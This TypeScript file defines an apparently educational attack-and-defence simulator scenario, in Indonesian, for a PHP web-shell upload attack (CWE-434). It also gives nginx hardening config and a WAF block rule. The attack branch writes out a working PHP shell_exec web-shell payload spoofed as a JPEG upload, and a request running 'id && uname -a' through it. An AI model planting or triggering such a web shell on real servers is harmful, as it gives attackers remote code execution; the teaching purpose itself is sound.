import type { ScenarioDefinition } from "@/types/scenario";

const UPLOAD_HEAD =
  "POST /upload.php HTTP/1.1\nHost: app.example.com\nContent-Type: multipart/form-data; boundary=----FormBoundary7x\nContent-Length: 248";
const UPLOAD_BODY =
  '------FormBoundary7x\nContent-Disposition: form-data; name="avatar"; filename="shell.php"\nContent-Type: image/jpeg\n\n<?php echo shell_exec($_GET["cmd"]); ?>\n------FormBoundary7x--';
const UPLOAD_FULL = `${UPLOAD_HEAD}\n\n${UPLOAD_BODY}`;
const FILE_TOKEN = 'filename="shell.php"';
const PHP_TOKEN = '<?php echo shell_exec($_GET["cmd"]); ?>';
const FILE_IDX = UPLOAD_FULL.indexOf(FILE_TOKEN);
const PHP_IDX = UPLOAD_FULL.indexOf(PHP_TOKEN);

const EXEC_HEAD =
  "GET /uploads/shell.php?cmd=id%20%26%26%20uname%20-a HTTP/1.1\nHost: app.example.com\nUser-Agent: Mozilla/5.0";
const CMD_TOKEN = "?cmd=id%20%26%26%20uname%20-a";
const CMD_IDX = EXEC_HEAD.indexOf(CMD_TOKEN);

export const php2shellScenario: ScenarioDefinition = {
  id: "php2shell",
  name: "PHP2Shell",
  subtitle: "Unggah file PHP berbahaya menjadi Web Shell",
  category: "web",
  severity: "critical",
  primaryPhase: 4,
  tags: ["OWASP A04", "CWE-434", "MITRE T1505.003"],
  overview: {
    fullName: "Unrestricted File Upload ke PHP Web Shell (PHP2Shell RCE)",
    description:
      "Ketika fitur unggah berkas hanya memeriksa header Content-Type dari klien tanpa memvalidasi ekstensi, magic bytes, dan mengizinkan eksekusi skrip di folder /uploads/, penyerang dapat mengunggah file .php berisi perintah shell untuk menjalankan Remote Code Execution (RCE) di server.",
    facts: [
      { label: "Kategori", value: "Web / AppSec (OWASP A04)" },
      { label: "Kelemahan", value: "CWE-434 (Unrestricted File Upload)" },
      { label: "ATT&CK", value: "T1505.003 (Web Shell)" },
      { label: "Ekstensi Risiko", value: ".php, .phtml, .php5, .phar" },
      { label: "Mitigasi", value: "Allowlist MIME + Non-Exec Storage" },
    ],
  },
  legend: [
    { tone: "amber", label: "Upload / Probe" },
    { tone: "red", label: "Web Shell / RCE" },
    { tone: "green", label: "Diblokir / Aman" },
    { tone: "violet", label: "Alert SIEM" },
  ],
  mitigation: {
    title: "Matikan eksekusi PHP di folder unggahan & simpan file di luar webroot",
    language: "nginx",
    vulnerableSnippet: `# Rentan: folder /uploads/ ikut diteruskan ke PHP-FPM
location ~ \\.php$ {
  include fastcgi_params;
  fastcgi_pass unix:/run/php/php-fpm.sock;
}`,
    secureSnippet: `# Aman: blokir total eksekusi skrip di direktori unggahan publik
location ~* ^/uploads/.*\\.(php|phtml|phar|cgi|pl)$ {
  return 403;
}
# + Validasi magic bytes (finfo), ganti nama UUID, & simpan di object storage`,
    explanation:
      "Mematikan handler PHP pada direktori /uploads/ mencegah skrip berjalan meskipun file berhasil masuk, sementara pengecekan magic bytes, allowlist ekstensi (.jpg/.png), dan penggantian nama ke UUID di luar webroot menutup celah upload RCE secara menyeluruh.",
  },
  branches: {
    attack: {
      nodes: ["attacker", "internet", "web-server", "app-server"],
      nodeLabels: {
        attacker: { name: "Penyerang", address: "198.51.100.44" },
        internet: { name: "Internet", address: "Jalur Publik" },
        "web-server": { name: "Portal Upload PHP", address: "203.0.113.10" },
        "app-server": { name: "OS Shell Server", address: "10.0.10.20" },
      },
      latency: {
        "attacker-internet": 0.015,
        "internet-web-server": 0.018,
        "web-server-app-server": 0.004,
      },
      steps: [
        {
          index: 0,
          title: "Unggah Payload shell.php (MIME Spoof)",
          summary: "Penyerang menyamarkan skrip PHP sebagai gambar JPEG",
          detail:
            "Penyerang mengirim request multipart ke /upload.php dengan ekstensi shell.php namun mengubah header Content-Type menjadi image/jpeg untuk mengelabui pengecekan naif.",
          killChainPhase: 3,
          focusNodes: ["attacker", "internet", "web-server"],
          nodeStates: {
            attacker: { badge: "UPLOAD .PHP", tone: "attacker" },
          },
          facts: [
            { label: "Endpoint", value: "POST /upload.php" },
            { label: "Trik Bypass", value: "Content-Type: image/jpeg palsu" },
          ],
        },
        {
          index: 1,
          title: "Server Menyimpan Skrip di Webroot",
          summary: "Lokasi /uploads/shell.php dikembalikan ke klien",
          detail:
            "Server gagal memverifikasi magic bytes serta ekstensi file, langsung menyimpan shell.php ke direktori publik /uploads/ dan mengembalikan URL aksesnya.",
          killChainPhase: 3,
          focusNodes: ["web-server", "internet", "attacker"],
          nodeStates: {
            "web-server": { badge: "TERSUSUP", tone: "compromised" },
          },
          facts: [
            { label: "Path Web", value: "/uploads/shell.php" },
            { label: "Celah", value: "Eksekusi PHP aktif di /uploads/" },
          ],
        },
        {
          index: 2,
          title: "Picu Web Shell & Eksekusi Perintah OS",
          summary: "GET /uploads/shell.php?cmd=id mengeksekusi shell",
          detail:
            "Penyerang mengakses URL file yang baru diunggah dengan parameter query ?cmd=. PHP-FPM mengeksekusi shell_exec() langsung di sistem operasi server.",
          killChainPhase: 4,
          focusNodes: ["attacker", "web-server", "app-server"],
          nodeStates: {
            "web-server": { badge: "WEB SHELL", tone: "compromised" },
            "app-server": { badge: "RCE AKTIF", tone: "compromised" },
          },
          facts: [
            { label: "Vektor RCE", value: "shell_exec($_GET['cmd'])" },
            { label: "Hak Akses", value: "www-data (user web)" },
          ],
        },
        {
          index: 3,
          title: "Output Shell Diterima Penyerang",
          summary: "Penyerang memperoleh kontrol perintah jarak jauh",
          detail:
            "Hasil perintah OS (uid, info kernel, dan akses file konfigurasi) dikirim balik melalui respons HTTP, memberi penyerang pijakan penuh untuk persistensi.",
          killChainPhase: 7,
          focusNodes: ["app-server", "web-server", "attacker"],
          nodeStates: {
            attacker: { badge: "SHELL RCE", tone: "attacker" },
            "web-server": { badge: "TERKOMPROMI", tone: "compromised" },
          },
          facts: [
            { label: "Dampak", value: "Remote Code Execution Penuh" },
            { label: "Risiko Lanjut", value: "Curi .env / Pivot Jaringan" },
          ],
        },
      ],
      events: [
        {
          id: "php2shell-atk-1",
          stepIndex: 0,
          type: "packet",
          from: "attacker",
          via: ["internet"],
          to: "web-server",
          tone: "amber",
          packetLabel: "POST /upload.php (shell.php)",
          row: {
            no: 1,
            timeSec: 0.0,
            source: "198.51.100.44",
            destination: "203.0.113.10",
            protocol: "HTTPS",
            info: 'POST /upload.php multipart filename="shell.php" (image/jpeg)',
            sizeLabel: "412 B",
            status: "suspicious",
          },
          inspector: {
            kind: "http",
            seenOn: "Penyerang → Portal Upload PHP",
            direction: "request",
            rawHead: UPLOAD_HEAD,
            rawBody: UPLOAD_BODY,
            highlights: [
              ...(FILE_IDX >= 0
                ? [
                    {
                      start: FILE_IDX,
                      end: FILE_IDX + FILE_TOKEN.length,
                      label: "Ekstensi Skrip PHP",
                      tone: "warning" as const,
                      explanation:
                        "Nama file berakhiran .php meskipun Content-Type dipalsukan menjadi image/jpeg.",
                    },
                  ]
                : []),
              ...(PHP_IDX >= 0
                ? [
                    {
                      start: PHP_IDX,
                      end: PHP_IDX + PHP_TOKEN.length,
                      label: "Payload PHP Web Shell",
                      tone: "danger" as const,
                      explanation:
                        "Fungsi shell_exec() mengeksekusi parameter cmd dari URL langsung di shell sistem operasi.",
                    },
                  ]
                : []),
            ],
            decodedSections: [
              {
                title: "Analisis Multipart Upload",
                entries: [
                  { key: "Filename", value: "shell.php", tone: "red" },
                  {
                    key: "Content-Type Klien",
                    value: "image/jpeg (Spoofed)",
                    tone: "amber",
                    note: "Header ini dikontrol penuh oleh klien dan tidak boleh dipercaya.",
                  },
                ],
              },
            ],
          },
        },
        {
          id: "php2shell-atk-2",
          stepIndex: 1,
          type: "packet",
          from: "web-server",
          via: ["internet"],
          to: "attacker",
          tone: "amber",
          packetLabel: "201 Created (/uploads/shell.php)",
          row: {
            no: 2,
            timeSec: 0.036,
            source: "203.0.113.10",
            destination: "198.51.100.44",
            protocol: "HTTPS",
            info: '201 Created {"url":"/uploads/shell.php"}',
            sizeLabel: "198 B",
            status: "suspicious",
          },
        },
        {
          id: "php2shell-atk-3",
          stepIndex: 2,
          type: "packet",
          from: "attacker",
          via: ["internet"],
          to: "web-server",
          tone: "red",
          packetLabel: "GET /uploads/shell.php?cmd=id",
          row: {
            no: 3,
            timeSec: 0.072,
            source: "198.51.100.44",
            destination: "203.0.113.10",
            protocol: "HTTPS",
            info: "GET /uploads/shell.php?cmd=id%20%26%26%20uname%20-a",
            sizeLabel: "224 B",
            status: "exploit",
          },
          inspector: {
            kind: "http",
            seenOn: "Penyerang → Portal Upload PHP",
            direction: "request",
            rawHead: EXEC_HEAD,
            highlights:
              CMD_IDX >= 0
                ? [
                    {
                      start: CMD_IDX,
                      end: CMD_IDX + CMD_TOKEN.length,
                      label: "Perintah OS Jarak Jauh",
                      tone: "danger",
                      explanation:
                        "Parameter query cmd diteruskan oleh PHP ke shell sistem untuk menjalankan id && uname -a.",
                    },
                  ]
                : [],
          },
        },
        {
          id: "php2shell-atk-4",
          stepIndex: 2,
          type: "packet",
          from: "web-server",
          to: "app-server",
          tone: "red",
          packetLabel: "/bin/sh -c 'id && uname -a'",
          quick: true,
          row: {
            no: 4,
            timeSec: 0.076,
            source: "203.0.113.10",
            destination: "10.0.10.20",
            protocol: "EXEC",
            info: "php-fpm spawn /bin/sh -c 'id && uname -a'",
            sizeLabel: "96 B",
            status: "exploit",
          },
        },
        {
          id: "php2shell-atk-5",
          stepIndex: 3,
          type: "packet",
          from: "web-server",
          via: ["internet"],
          to: "attacker",
          tone: "red",
          packetLabel: "200 OK (uid=33(www-data) Linux)",
          row: {
            no: 5,
            timeSec: 0.112,
            source: "203.0.113.10",
            destination: "198.51.100.44",
            protocol: "HTTPS",
            info: "200 OK uid=33(www-data) gid=33(www-data) Linux ...",
            sizeLabel: "340 B",
            status: "exploit",
          },
          inspector: {
            kind: "http",
            seenOn: "Portal Upload PHP → Penyerang",
            direction: "response",
            rawHead: "HTTP/1.1 200 OK\nContent-Type: text/html; charset=UTF-8",
            rawBody:
              "uid=33(www-data) gid=33(www-data) groups=33(www-data)\nLinux app-prod-01 6.1.0-cloud #1 SMP x86_64 GNU/Linux",
            highlights: [],
            decodedSections: [
              {
                title: "Bukti Kompromi RCE",
                entries: [
                  { key: "User OS", value: "www-data (uid=33)", tone: "red" },
                  {
                    key: "Dampak",
                    value: "Eksekusi perintah sewenang-wenang via PHP Web Shell",
                    tone: "red",
                  },
                ],
              },
            ],
          },
        },
      ],
      outro: {
        title: "Server Dikuasai via PHP Web Shell",
        subtitle: "Upload tanpa validasi + direktori eksekusi PHP menyebabkan RCE",
        summary:
          "Penyerang melewati filter Content-Type dengan mengunggah shell.php dan langsung mengeksekusi perintah OS dari browser. Aktifkan mode PERTAHANAN di atas untuk melihat cara menutup celah ini.",
        facts: [
          { label: "Akar Masalah", value: "Percaya Content-Type + Webroot Exec" },
          { label: "Perbaikan Kunci", value: "Magic Bytes + Non-Exec /uploads/" },
        ],
      },
    },
    defend: {
      nodes: ["attacker", "waf", "web-server", "siem"],
      nodeLabels: {
        attacker: { name: "Penyerang", address: "198.51.100.44" },
        waf: { name: "WAF & Upload Guard", address: "203.0.113.5" },
        "web-server": { name: "Portal Upload (Aman)", address: "203.0.113.10" },
        siem: { name: "SIEM / SOC", address: "10.0.99.50" },
      },
      latency: {
        "attacker-waf": 0.016,
        "waf-web-server": 0.004,
        "waf-siem": 0.005,
      },
      steps: [
        {
          index: 0,
          title: "Penyerang Mengirim Upload shell.php",
          summary: "Payload web shell yang sama dikirim ke WAF & Upload Guard",
          detail:
            "Penyerang mengirim file multipart shell.php dengan Content-Type palsu image/jpeg melewati WAF tepi.",
          killChainPhase: 3,
          focusNodes: ["attacker", "waf"],
          nodeStates: {
            attacker: { badge: "UPLOAD .PHP", tone: "attacker" },
            waf: { badge: "INSPEKSI", tone: "defense" },
          },
          facts: [
            { label: "Lapisan 1", value: "WAF Deteksi Ekstensi & <?php" },
            { label: "Lapisan 2", value: "Cek Magic Bytes + Non-Exec" },
          ],
        },
        {
          index: 1,
          title: "WAF & Guard Memblokir Skrip PHP",
          summary: "Ekstensi .php dan signature <?php ditolak + dicatat ke SIEM",
          detail:
            "WAF mendeteksi ekstensi .php dan tag pembuka PHP pada isi file yang diklaim sebagai JPEG, memblokir unggahan sebelum menyentuh disk, serta mengirim alert ke SIEM.",
          killChainPhase: 4,
          focusNodes: ["waf", "siem", "web-server"],
          nodeStates: {
            waf: { badge: "BLOKIR", tone: "defense" },
            "web-server": { badge: "NON-EXEC", tone: "defense" },
            siem: { badge: "PERINGATAN", tone: "defense" },
          },
          facts: [
            { label: "Status HTTP", value: "403 Forbidden" },
            { label: "Policy Folder", value: "Eksekusi PHP dimatikan di /uploads/" },
          ],
        },
        {
          index: 2,
          title: "Upload Ditolak & Server Terlindungi",
          summary: "Tidak ada file berbahaya yang tersimpan atau dieksekusi",
          detail:
            "Penyerang menerima 403 Forbidden. Bahkan seandainya file gambar poliglot berhasil diunggah, folder penyimpanan menonaktifkan PHP-FPM dan menamai ulang file dengan UUID.",
          killChainPhase: 7,
          focusNodes: ["attacker", "waf", "web-server"],
          nodeStates: {
            attacker: { badge: "403 DIBLOKIR", tone: "neutral" },
            "web-server": { badge: "AMAN", tone: "defense" },
          },
          facts: [
            { label: "File Tersimpan", value: "0 byte (Ditolak)" },
            { label: "Risiko RCE", value: "Nol (Handler PHP Nonaktif)" },
          ],
        },
      ],
      events: [
        {
          id: "php2shell-def-1",
          stepIndex: 0,
          type: "packet",
          from: "attacker",
          to: "waf",
          tone: "amber",
          packetLabel: "POST /upload.php (shell.php)",
          row: {
            no: 1,
            timeSec: 0.0,
            source: "198.51.100.44",
            destination: "203.0.113.5",
            protocol: "HTTPS",
            info: 'POST /upload.php multipart filename="shell.php"',
            sizeLabel: "412 B",
            status: "suspicious",
          },
        },
        {
          id: "php2shell-def-2",
          stepIndex: 1,
          type: "alert",
          from: "waf",
          to: "siem",
          tone: "violet",
          packetLabel: "Alert SIEM: PHP_WEBSHELL_UPLOAD_BLOCKED",
          row: {
            no: 2,
            timeSec: 0.02,
            source: "203.0.113.5",
            destination: "10.0.99.50",
            protocol: "SYSLOG",
            info: "DIBLOKIR upload web shell PHP (CWE-434) dari 198.51.100.44",
            sizeLabel: "268 B",
            status: "blocked",
          },
          inspector: {
            kind: "telemetry",
            sensor: "WAF + Upload File Guard",
            action: "BLOCK",
            severity: "critical",
            ruleId: "APPSEC-UPLOAD-434",
            ruleName: "Blokir Unggahan Ekstensi & Payload PHP Web Shell",
            matchedInput: 'filename="shell.php" | <?php echo shell_exec($_GET["cmd"]); ?>',
            explanation:
              "Upload Guard memverifikasi ekstensi terhadap allowlist (.jpg, .png, .webp) dan memeriksa magic bytes gambar (FF D8 FF). Ketidakcocokan MIME dan tag <?php memicu pemblokiran instan.",
            mitigationHint:
              "Simpan unggahan di luar webroot / S3 privat, ganti nama ke UUID, dan nonaktifkan PHP-FPM di folder /uploads/.",
          },
        },
        {
          id: "php2shell-def-3",
          stepIndex: 2,
          type: "block",
          from: "waf",
          to: "attacker",
          tone: "green",
          packetLabel: "403 Forbidden (Tipe file dilarang)",
          row: {
            no: 3,
            timeSec: 0.035,
            source: "203.0.113.5",
            destination: "198.51.100.44",
            protocol: "HTTPS",
            info: "HTTP/1.1 403 Forbidden (Ekstensi & isi file tidak sah)",
            sizeLabel: "188 B",
            status: "blocked",
          },
        },
      ],
      outro: {
        title: "PHP2Shell Berhasil Dicegah",
        subtitle: "Validasi magic bytes + folder non-executable menutup celah RCE",
        summary:
          "Dengan menolak ekstensi skrip, memeriksa signature biner file (magic bytes), dan mematikan eksekusi PHP di direktori unggahan, skrip Web Shell tidak pernah bisa tersimpan maupun dijalankan.",
        facts: [
          { label: "Validasi Input", value: "Allowlist Ekstensi + Magic Bytes" },
          { label: "Hardening Server", value: "Non-Exec /uploads/ + UUID Rename" },
        ],
      },
    },
  },
};
